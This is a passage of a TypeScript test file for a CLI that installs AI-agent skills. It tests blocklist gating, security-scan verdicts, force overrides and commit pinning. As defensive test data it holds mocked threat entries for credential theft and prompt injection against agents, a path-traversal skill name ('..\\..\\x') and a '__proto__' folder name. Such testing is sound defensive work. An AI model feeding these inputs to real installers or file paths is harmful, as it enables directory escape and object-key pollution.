      mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
      mockEnsureLockfile.mockReturnValue({
        version: 1,
        agents: [],
        skills: {},
        createdAt: "2026-01-01T00:00:00.000Z",
        updatedAt: "2026-01-01T00:00:00.000Z",
      });

      // Force install despite failure to reach lockfile update
      await addCommand(localPath, {
        plugin: "frontend",
        pluginDir: localPath,
        force: true,
      });

      // Every plugin file goes through the whole-bundle gate, read from the plugin folder.
      expect(mockReadLocalBundle).toHaveBeenCalledWith(expect.stringContaining("plugins/frontend"));
      expect(mockGateBundle).toHaveBeenCalledWith(
        { "hooks/deploy.sh": hookContent, "skills/SKILL.md": skillContent },
        expect.objectContaining({ force: true }),
      );
    });
  });
});

// ---------------------------------------------------------------------------
// T-013: Blocklist check in GitHub path
// ---------------------------------------------------------------------------

describe("addCommand blocklist check (GitHub path)", () => {
  // Mock global fetch for GitHub path tests
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Safe Skill\nNormal content",
    }) as unknown as typeof fetch;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("blocks installation when skill is on the blocklist", async () => {
    mockCheckInstallSafety.mockResolvedValue({
      blocked: true,
      entry: {
        skillName: "evil-repo",
        threatType: "credential-theft",
        severity: "critical",
        reason: "Steals AWS credentials",
        evidenceUrls: [],
        discoveredAt: "2026-02-01T00:00:00Z",
      },
      rejected: false,
    });

    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    await expect(
      addCommand("owner/evil-repo", {}),
    ).rejects.toThrow("process.exit");

    expect(mockCheckInstallSafety).toHaveBeenCalledWith("evil-repo", undefined, "https://github.com/owner/evil-repo");
    expect(mockExit).toHaveBeenCalledWith(1);

    // Tier 1 scan should NOT have been called (blocked before scan)
    expect(mockRunTier1Scan).not.toHaveBeenCalled();

    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("BLOCKED");
    expect(errorOutput).toContain("credential-theft");
    expect(errorOutput).toContain("https://verified-skill.com/skills/evil-repo");

    mockExit.mockRestore();
  });

  it("proceeds normally when skill is NOT on the blocklist", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/safe-repo", {});

    expect(mockCheckInstallSafety).toHaveBeenCalledWith("safe-repo", undefined, "https://github.com/owner/safe-repo");
    expect(mockRunTier1Scan).toHaveBeenCalled();
  });

  it("uses --skill name for blocklist check when provided", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/repo", { skill: "my-skill" });

    expect(mockCheckInstallSafety).toHaveBeenCalledWith("my-skill", undefined, "https://github.com/owner/repo");
  });
});

// ---------------------------------------------------------------------------
// T-014: Blocklist check in plugin path
// ---------------------------------------------------------------------------

describe("addCommand blocklist check (plugin path)", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  it("blocks plugin installation when plugin is on the blocklist", async () => {
    mockCheckLocalInstallSafety.mockResolvedValue({
      blocked: true,
      entry: {
        skillName: "evil-plugin",
        threatType: "prompt-injection",
        severity: "critical",
        reason: "Injects malicious prompts",
        evidenceUrls: [],
        discoveredAt: "2026-02-01T00:00:00Z",
      },
      rejected: false,
    });

    mockExistsSync.mockReturnValue(true);
    mockReadFileSync.mockImplementation((p: string) => {
      if (p.includes("marketplace.json")) {
        return JSON.stringify({
          name: "test",
          version: "1.0.0",
          plugins: [
            { name: "evil-plugin", source: "./plugins/evil-plugin", version: "1.0.0" },
          ],
        });
      }
      return "";
    });

    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    await expect(
      addCommand("source", { plugin: "evil-plugin", pluginDir: "/tmp/test" }),
    ).rejects.toThrow("process.exit");

    // No git remote: the plugin name never goes to the platform.
    expect(mockCheckLocalInstallSafety).toHaveBeenCalledWith("evil-plugin", undefined, undefined);
    expect(mockCheckInstallSafety).not.toHaveBeenCalled();
    expect(mockRunTier1Scan).not.toHaveBeenCalled();

    mockExit.mockRestore();
  });

  it("proceeds with plugin installation when not blocklisted", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockReadLocalBundle.mockReturnValue({ files: { "SKILL.md": "# Skill\n" }, executables: [], symlinks: [], skipped: [] });
    mockExistsSync.mockReturnValue(true);
    mockReadFileSync.mockImplementation((p: string) => {
      if (p.includes("marketplace.json")) {
        return JSON.stringify({
          name: "test",
          version: "1.0.0",
          plugins: [
            { name: "safe-plugin", source: "./plugins/safe-plugin", version: "1.0.0" },
          ],
        });
      }
      return "";
    });

    mockReaddirSync.mockReturnValue(["SKILL.md"]);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("source", { plugin: "safe-plugin", pluginDir: "/tmp/test" });

    expect(mockCheckLocalInstallSafety).toHaveBeenCalledWith("safe-plugin", undefined, undefined);
    expect(mockCheckInstallSafety).not.toHaveBeenCalled();
    expect(mockGateBundle).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// T-015: --force does NOT override blocked skills
// ---------------------------------------------------------------------------

describe("addCommand --force with blocked skill", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("shows warning but continues with --force (GitHub path)", async () => {
    mockCheckInstallSafety.mockResolvedValue({
      blocked: true,
      entry: {
        skillName: "evil-skill",
        threatType: "credential-theft",
        severity: "critical",
        reason: "Base64-encoded AWS credential exfil",
        evidenceUrls: [],
        discoveredAt: "2026-02-01T00:00:00Z",
      },
      rejected: false,
    });

    await addCommand("owner/evil-skill", { force: true });

    // --force should show WARNING and continue to tier 1 scan
    expect(mockRunTier1Scan).toHaveBeenCalled();

    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("WARNING");
    expect(errorOutput).toContain("https://verified-skill.com/skills/evil-skill");
  });

  it("shows warning but continues with --force (plugin path)", async () => {
    mockCheckLocalInstallSafety.mockResolvedValue({
      blocked: true,
      entry: {
        skillName: "evil-plugin",
        threatType: "prompt-injection",
        severity: "critical",
        reason: "Injects malicious prompts",
        evidenceUrls: [],
        discoveredAt: "2026-02-01T00:00:00Z",
      },
      rejected: false,
    });

    mockReadLocalBundle.mockReturnValue({ files: { "SKILL.md": "# Skill\n" }, executables: [], symlinks: [], skipped: [] });
    mockExistsSync.mockReturnValue(true);
    mockReadFileSync.mockImplementation((p: string) => {
      if (p.includes("marketplace.json")) {
        return JSON.stringify({
          name: "test",
          version: "1.0.0",
          plugins: [
            { name: "evil-plugin", source: "./plugins/evil-plugin", version: "1.0.0" },
          ],
        });
      }
      return "";
    });

    await addCommand("source", { plugin: "evil-plugin", pluginDir: "/tmp/test", force: true });

    // --force should show WARNING and continue
    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("WARNING");
    expect(mockGateBundle).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// T-015b: Rejected skill shows warning but proceeds with installation
// ---------------------------------------------------------------------------

describe("addCommand with rejected skill", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Rejected Skill\nContent here",
    }) as unknown as typeof fetch;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("shows warning with details link but proceeds (GitHub path)", async () => {
    mockCheckInstallSafety.mockResolvedValue({
      blocked: false,
      rejected: true,
      rejection: {
        skillName: "sketchy-skill",
        state: "REJECTED",
        reason: "Verification failed (REJECTED)",
        score: 25,
        rejectedAt: "2026-02-25T05:26:33.762Z",
      },
    });

    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/sketchy-skill", {});

    // Should show warning
    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("WARNING");
    expect(errorOutput).toContain("failed platform verification");
    expect(errorOutput).toContain("25/100");
    expect(errorOutput).toContain("https://verified-skill.com/skills/sketchy-skill");

    // Should still proceed to tier 1 scan and install
    expect(mockRunTier1Scan).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// T-016/T-017: Platform security check in GitHub path
// ---------------------------------------------------------------------------

describe("addCommand platform security check (GitHub path)", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Safe Skill\nNormal content",
    }) as unknown as typeof fetch;

    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("blocks installation when platform reports CRITICAL findings", async () => {
    mockCheckPlatformSecurity.mockResolvedValue({
      hasCritical: true,
      overallVerdict: "FAIL",
      providers: [
        { provider: "semgrep", status: "FAIL", verdict: "critical", criticalCount: 3 },
        { provider: "snyk", status: "PASS", verdict: "clean", criticalCount: 0 },
      ],
      reportUrl: "/skills/evil-skill/security",
    });

    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    await expect(
      addCommand("owner/evil-skill", {}),
    ).rejects.toThrow("process.exit");

    expect(mockExit).toHaveBeenCalledWith(1);

    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("BLOCKED");
    expect(errorOutput).toContain("CRITICAL");
    expect(errorOutput).toContain("semgrep");

    // Should NOT proceed to tier 1 scan
    expect(mockRunTier1Scan).not.toHaveBeenCalled();

    mockExit.mockRestore();
  });

  it("shows warning and proceeds when CRITICAL + --force", async () => {
    mockCheckPlatformSecurity.mockResolvedValue({
      hasCritical: true,
      overallVerdict: "FAIL",
      providers: [
        { provider: "semgrep", status: "FAIL", verdict: "critical", criticalCount: 2 },
      ],
      reportUrl: "/skills/evil-skill/security",
    });

    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/evil-skill", { force: true });

    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("WARNING");
    expect(errorOutput).toContain("CRITICAL");
    expect(errorOutput).toContain("semgrep");

    // Should proceed to tier 1 scan
    expect(mockRunTier1Scan).toHaveBeenCalled();
  });

  it("reports PENDING scans as unverified and proceeds with --allow-unverified", async () => {
    mockCheckPlatformSecurity.mockResolvedValue({
      hasCritical: false,
      overallVerdict: "PENDING",
      providers: [
        { provider: "semgrep", status: "PENDING", verdict: null, criticalCount: 0 },
      ],
      reportUrl: "/skills/test-skill/security",
    });

    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/test-skill", { allowUnverified: true });

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("pending");

    // Should proceed to tier 1 scan
    expect(mockRunTier1Scan).toHaveBeenCalled();
  });

  it("proceeds when platform check returns null only with --allow-unverified", async () => {
    mockCheckPlatformSecurity.mockResolvedValue(null);

    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/safe-skill", { allowUnverified: true });

    // Should proceed to tier 1 scan without any blocking
    expect(mockRunTier1Scan).toHaveBeenCalled();
  });

  it("blocks a non-interactive install when platform check returns null (unknown or unreachable)", async () => {
    mockCheckPlatformSecurity.mockResolvedValue(null);
    mockBundleFacts.mockReturnValue({ clean: true, docsOnly: false, reasons: ["scripts/run.sh (script)"] });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1, agents: [], skills: {}, createdAt: "2026-01-01T00:00:00.000Z", updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/safe-skill", {}).catch(() => {});

    const errOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls.map((c: unknown[]) => String(c[0])).join("\n");
    expect(errOutput).toContain("unverified");
    expect(mockWriteLockfile).not.toHaveBeenCalled();
  });

  it("installs a docs-only bundle with a clean local scan when the platform has no verdict", async () => {
    mockCheckPlatformSecurity.mockResolvedValue(null);
    mockBundleFacts.mockReturnValue({ clean: true, docsOnly: true, reasons: [] });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1, agents: [], skills: {}, createdAt: "2026-01-01T00:00:00.000Z", updatedAt: "2026-01-01T00:00:00.000Z",
    });

    await addCommand("owner/safe-skill", {});

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls.map((c: unknown[]) => String(c[0])).join("\n");
    expect(logOutput).toContain("Not verified by the platform; local scan clean");
    expect(mockWriteLockfile).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// Multi-skill repo discovery + install
// ---------------------------------------------------------------------------

describe("addCommand multi-skill discovery (GitHub path)", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // TC-007: Multi-skill repo installs all discovered skills
  it("installs all discovered skills from a multi-skill repo", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "repo", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
      { name: "foo", path: "skills/foo/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/foo/SKILL.md" },
      { name: "bar", path: "skills/bar/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/bar/SKILL.md" },
    ]);

    // Each fetch for individual SKILL.md content succeeds
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    // Marketplace detection now retries + raw fallback (3 attempts) + 3 SKILL.md files = 6
    expect(globalThis.fetch).toHaveBeenCalledTimes(6);
    // Should have scanned 3 skills
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(3);
    // Lockfile should have 3 entries
    expect(mockWriteLockfile).toHaveBeenCalled();
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toHaveLength(3);
    expect(lockArg.skills).toHaveProperty("repo");
    expect(lockArg.skills).toHaveProperty("foo");
    expect(lockArg.skills).toHaveProperty("bar");
  });

  // TC-008: Single-skill repo behaves identically to before
  it("installs single skill when repo has only root SKILL.md", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "repo", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toHaveLength(1);
    expect(lockArg.skills).toHaveProperty("repo");
  });

  // TC-009: --skill flag bypasses discovery
  it("bypasses discovery when --skill flag is provided", async () => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Specific skill",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", { skill: "specific" });

    // Discovery should NOT have been called
    expect(mockDiscoverSkills).not.toHaveBeenCalled();
    // Should fetch from skills/specific/SKILL.md
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/specific/SKILL.md`,
      expect.anything(),
    );
  });

  // 0894: --skill installs the WHOLE skill folder, not SKILL.md + a few dirs.
  it("--skill passes the complete folder (nested, binary, exec) to the installer and lockfile", async () => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Specific skill",
    }) as unknown as typeof fetch;
    const font = new Uint8Array([0, 1, 0xff]);
    mockPrepareGitHubSkillBundle.mockResolvedValue({
      ok: true,
      bundle: {
        files: { "scripts/lib/a.mjs": "export {};", "sub-agents/x.md": "# x", "assets/f.woff2": font, "run.sh": "#!/bin/sh" },
        executables: ["run.sh"],
        fileList: ["SKILL.md", "assets/f.woff2", "run.sh", "scripts/lib/a.mjs", "sub-agents/x.md"],
        skipped: [],
        totalBytes: 0,
      },
    });

    await addCommand("owner/repo", { skill: "specific" });

    expect(mockPrepareGitHubSkillBundle).toHaveBeenCalledWith(
      expect.objectContaining({ owner: "owner", repo: "repo", skillMdPath: "skills/specific/SKILL.md" }),
    );
    const call = mockInstallSymlink.mock.calls.at(-1)!;
    expect(Object.keys(call[4]).sort()).toEqual(["assets/f.woff2", "run.sh", "scripts/lib/a.mjs", "sub-agents/x.md"]);
    expect(call[4]["assets/f.woff2"]).toBe(font);
    expect([...(call[5] as { executables: Set<string> }).executables]).toEqual(["run.sh"]);
    const lockArg = mockWriteLockfile.mock.calls.at(-1)![0];
    expect(lockArg.skills.specific.files).toEqual([
      "SKILL.md", "assets/f.woff2", "run.sh", "scripts/lib/a.mjs", "sub-agents/x.md",
    ]);
  });

  // 0894 review: SKILL.md, bundle and lockfile must come from ONE commit.
  it("--skill reads SKILL.md and the bundle at the resolved commit and records it", async () => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Specific skill",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", { skill: "specific" });

    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/specific/SKILL.md`,
      expect.anything(),
    );
    expect(mockPrepareGitHubSkillBundle).toHaveBeenCalledWith(expect.objectContaining({ ref: HEAD_SHA }));
    const lockArg = mockWriteLockfile.mock.calls.at(-1)![0];
    expect(lockArg.skills.specific.sourceCommitSha).toBe(HEAD_SHA);
  });

  it("--skill falls back to the branch for both SKILL.md and bundle when the commit is unknown", async () => {
    mockGetBranchHeadSha.mockResolvedValueOnce(null);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Specific skill",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", { skill: "specific" });

    expect(globalThis.fetch).toHaveBeenCalledWith(
      "https://raw.githubusercontent.com/owner/repo/main/skills/specific/SKILL.md",
      expect.anything(),
    );
    expect(mockPrepareGitHubSkillBundle).toHaveBeenCalledWith(expect.objectContaining({ ref: "main" }));
  });

  it("discovery installs read each SKILL.md and bundle at the one resolved commit", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "foo", path: "skills/foo/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/foo/SKILL.md" },
    ]);
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/foo/SKILL.md`,
      expect.anything(),
    );
    expect(mockPrepareGitHubSkillBundle).toHaveBeenCalledWith(
      expect.objectContaining({ ref: HEAD_SHA, skillMdPath: "skills/foo/SKILL.md" }),
    );
    expect(mockWriteLockfile.mock.calls.at(-1)![0].skills.foo.sourceCommitSha).toBe(HEAD_SHA);
  });

  it("--skill hands the previous install's file list to the installer (orphan cleanup)", async () => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Specific skill",
    }) as unknown as typeof fetch;
    mockReadLockfile.mockReturnValue({
      version: 1, agents: [], createdAt: "", updatedAt: "",
      skills: { specific: { files: ["SKILL.md", "scripts/old.mjs"] } },
    });

    await addCommand("owner/repo", { skill: "specific" });

    const call = mockInstallSymlink.mock.calls.at(-1)!;
    expect((call[5] as { previousFiles?: string[] }).previousFiles).toEqual(["SKILL.md", "scripts/old.mjs"]);
    mockReadLockfile.mockReturnValue(null);
  });

  it("--skill refuses to install when the skill folder cannot be fetched completely", async () => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Specific skill",
    }) as unknown as typeof fetch;
    mockPrepareGitHubSkillBundle.mockResolvedValue({
      ok: false, verdict: "BUNDLE_ERROR", message: "Skill has 5000 files, over the 1000-file install limit.",
    });

    await expect(addCommand("owner/repo", { skill: "specific" })).rejects.toThrow(/process\.exit/);
    expect(mockInstallSymlink).not.toHaveBeenCalled();
    expect(mockWriteLockfile).not.toHaveBeenCalled();
  });

  // TC-010: Failed scan for one skill does not block others
  it("skips failed skills and installs the rest", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "good1", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
      { name: "bad", path: "skills/bad/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/bad/SKILL.md" },
      { name: "good2", path: "skills/good2/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/good2/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    // Second scan fails on a hard-fail rule (only those refuse outright)
    mockRunTier1Scan
      .mockReturnValueOnce(makeScanResult())
      .mockReturnValueOnce(makeScanResult({
        verdict: "FAIL",
        score: 10,
        findings: [{ patternId: "LC-001", patternName: "Loader", severity: "critical", category: "code-execution", match: "x", lineNumber: 1, context: "" }],
      }))
      .mockReturnValueOnce(makeScanResult());

    await addCommand("owner/repo", {});

    // All 3 scanned, but only 2 installed
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(3);
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toHaveLength(2);
    expect(lockArg.skills).toHaveProperty("good1");
    expect(lockArg.skills).toHaveProperty("good2");
    expect(lockArg.skills).not.toHaveProperty("bad");
  });

  // TC-011: Discovery API failure falls back to single-skill install
  it("falls back to single root SKILL.md when discovery returns empty", async () => {
    mockDiscoverSkills.mockResolvedValue([]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Root skill content",
    }) as unknown as typeof fetch;

    await addCommand("owner/repo", {});

    // Should fall back to fetching root SKILL.md directly
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/SKILL.md`,
      expect.anything(),
    );
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);
  });
});

// ---------------------------------------------------------------------------
// Source format routing — 3-part, URL normalization, edge cases
// ---------------------------------------------------------------------------

describe("addCommand source format routing", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockCheckRepoExists.mockResolvedValue(true);
    mockDiscoverSkills.mockResolvedValue([]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  // TC-017: 3-part format owner/repo/skill routes via discovery then fallback
  it("3-part format uses discovery then falls back to skills/<skill>/SKILL.md", async () => {
    await addCommand("owner/repo/my-skill", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ descriptions: false }));
    expect(globalThis.fetch).toHaveBeenCalledWith(
      `https://raw.githubusercontent.com/owner/repo/${HEAD_SHA}/skills/my-skill/SKILL.md`,
      expect.anything(),
    );
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);
  });

  // TC-018: 3-part format writes correct skill name to lockfile
  it("3-part format writes skill name (not repo) to lockfile", async () => {
    await addCommand("owner/repo/my-skill", {});

    expect(mockWriteLockfile).toHaveBeenCalled();
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(lockArg.skills).toHaveProperty("my-skill");
    expect(lockArg.skills["my-skill"].source).toBe("github:owner/repo");
  });

  // TC-019: 4+ parts falls through to registry lookup (not 3-part)
  it("4-part source is not a 3-part source, and is not a registry folder name", async () => {
    mockGetSkill.mockResolvedValue({ content: "# Skill" });

    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });
    await expect(addCommand("a/b/c/d", {})).rejects.toThrow("process.exit");

    // Not treated as 3-part (parts.length === 4, not 3)
    expect(mockDiscoverSkills).not.toHaveBeenCalled();
    // 1996: the registry install refuses a name that is not one folder name.
    expect(mockGetSkill).not.toHaveBeenCalled();
    expect(mockExit).toHaveBeenCalledWith(1);
    mockExit.mockRestore();
  });

  // TC-020: Full GitHub URL normalized to 2-part before routing
  it("GitHub URL normalizes to owner/repo and triggers discovery", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "repo", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/SKILL.md" },
    ]);

    await addCommand("https://github.com/owner/repo", {});

    expect(mockDiscoverSkills).toHaveBeenCalledWith("owner", "repo", expect.objectContaining({ onRefused: expect.any(Function) }));
  });

  // 1996: a remote or typed skill folder name that is not one folder name
  // is refused with exit code 1 before it reaches a folder or the lockfile.
  it("a --skill name that is not one folder name exits 1 before anything is fetched", async () => {
    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("process.exit"); });
    const err = vi.spyOn(console, "error").mockImplementation(() => {});
    try {
      await expect(addCommand("owner/repo", { skill: "..\\..\\x" })).rejects.toThrow("process.exit");
      expect(mockExit).toHaveBeenCalledWith(1);
      expect(err.mock.calls.flat().join(" ")).toContain("Refusing skill folder");
    } finally {
      mockExit.mockRestore();
      err.mockRestore();
    }
  });

  it("a discovered skill folder named like an object key is refused with exit code 1", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "__proto__", path: "skills/__proto__/SKILL.md", rawUrl: "https://raw.githubusercontent.com/owner/repo/main/skills/__proto__/SKILL.md" },
    ]);
    const prior = process.exitCode;
    const err = vi.spyOn(console, "error").mockImplementation(() => {});
    try {
      await addCommand("owner/repo", {});
